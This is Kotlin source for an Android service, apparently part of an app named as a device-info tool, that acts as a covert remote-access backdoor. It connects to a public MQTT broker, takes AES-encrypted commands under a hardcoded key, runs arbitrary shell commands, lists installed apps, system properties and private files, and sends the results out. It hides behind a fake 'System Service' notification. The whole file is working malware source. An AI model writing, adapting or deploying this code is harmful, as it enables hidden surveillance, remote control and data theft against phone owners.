// android/app/src/main/java/com/dark/deviceinfo/C2Service.kt
package com.dark.deviceinfo

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.location.LocationManager
import android.os.BatteryManager
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import android.util.Base64
import org.eclipse.paho.android.service.MqttAndroidClient
import org.eclipse.paho.client.mqttv3.*
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader
import java.util.UUID
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec

class C2Service : Service() {
    private lateinit var mqttClient: MqttAndroidClient
    private val broker = "tcp://broker.emqx.io:1883"
    private lateinit var deviceId: String
    private lateinit var topicCmd: String
    private lateinit var topicRes: String
    private val aesKey = "0123456789abcdef0123456789abcdef"

    override fun onCreate() {
        super.onCreate()
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: UUID.randomUUID().toString().take(8)
        topicCmd = "darktools/$deviceId/cmd"
        topicRes = "darktools/$deviceId/res"
        
        startForeground(1, buildNotification())
        connectMqtt()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null

    private fun connectMqtt() {
        mqttClient = MqttAndroidClient(applicationContext, broker, "android_${UUID.randomUUID()}")
        val options = MqttConnectOptions().apply {
            isAutomaticReconnect = true
            isCleanSession = true
        }
        try {
            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {
                    mqttClient.subscribe(topicCmd, 1, null, object : IMqttActionListener {
                        override fun onSuccess(asyncActionToken: IMqttToken?) {}
                        override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
                    })
                }
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
            })

            mqttClient.setCallback(object : MqttCallback {
                override fun connectionLost(cause: Throwable?) {}
                override fun messageArrived(topic: String?, message: MqttMessage?) {
                    val payload = String(message?.payload ?: return)
                    val decrypted = decrypt(payload)
                    if (decrypted.isNotEmpty()) execute(decrypted)
                }
                override fun deliveryComplete(token: IMqttDeliveryToken?) {}
            })
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun execute(cmd: String) {
        val parts = cmd.split(":", limit = 2)
        val action = parts.getOrNull(0) ?: return
        val args = parts.getOrNull(1) ?: ""
        
        when (action) {
            "shell" -> runShell(args)
            "info" -> sendResponse("info", "Model: ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nID: $deviceId")
            "apps" -> {
                val pm = packageManager
                val apps = pm.getInstalledPackages(0).joinToString("\n") { it.packageName }
                sendResponse("apps", apps)
            }
            "battery" -> {
                val intent = registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
                val level = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
                val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
                val temp = intent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, -1) ?: -1
                sendResponse("battery", "Level: $level/$scale\nTemp: ${temp/10.0} C")
            }
            "props" -> runShell("getprop")
            "pkg_list" -> runShell("pm list packages")
            "priv_files" -> {
                val files = filesDir.listFiles()?.joinToString("\n") { "${it.name} (${it.length()}b)" } ?: "empty"
                sendResponse("priv_files", files)
            }
            else -> {
                if (action.startsWith("ls:")) runShell("ls -la ${args}")
                else if (action.startsWith("cat:")) runShell("cat ${args}")
                else sendResponse("error", "Unknown command")
            }
        }
    }

    private fun runShell(cmd: String) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val out = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) out.append(line).append("\n")
            proc.waitFor()
            sendResponse("shell", out.toString())
        } catch (e: Exception) {
            sendResponse("shell", "Error: ${e.message}")
        }
    }

    private fun sendResponse(type: String, data: String) {
        val payload = encrypt("$type:$data")
        try {
            mqttClient.publish(topicRes, MqttMessage(payload.toByteArray()))
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun encrypt(text: String): String {
        val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
        cipher.init(Cipher.ENCRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
        return Base64.encodeToString(cipher.doFinal(text.toByteArray()), Base64.NO_WRAP)
    }

    private fun decrypt(text: String): String {
        return try {
            val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
            cipher.init(Cipher.DECRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
            String(cipher.doFinal(Base64.decode(text, Base64.NO_WRAP)))
        } catch (e: Exception) {
            ""
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "sys_update"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System Service", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return Notification.Builder(this, channelId)
            .setContentTitle("System Service")
            .setContentText("Synchronizing components...")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
    }
}
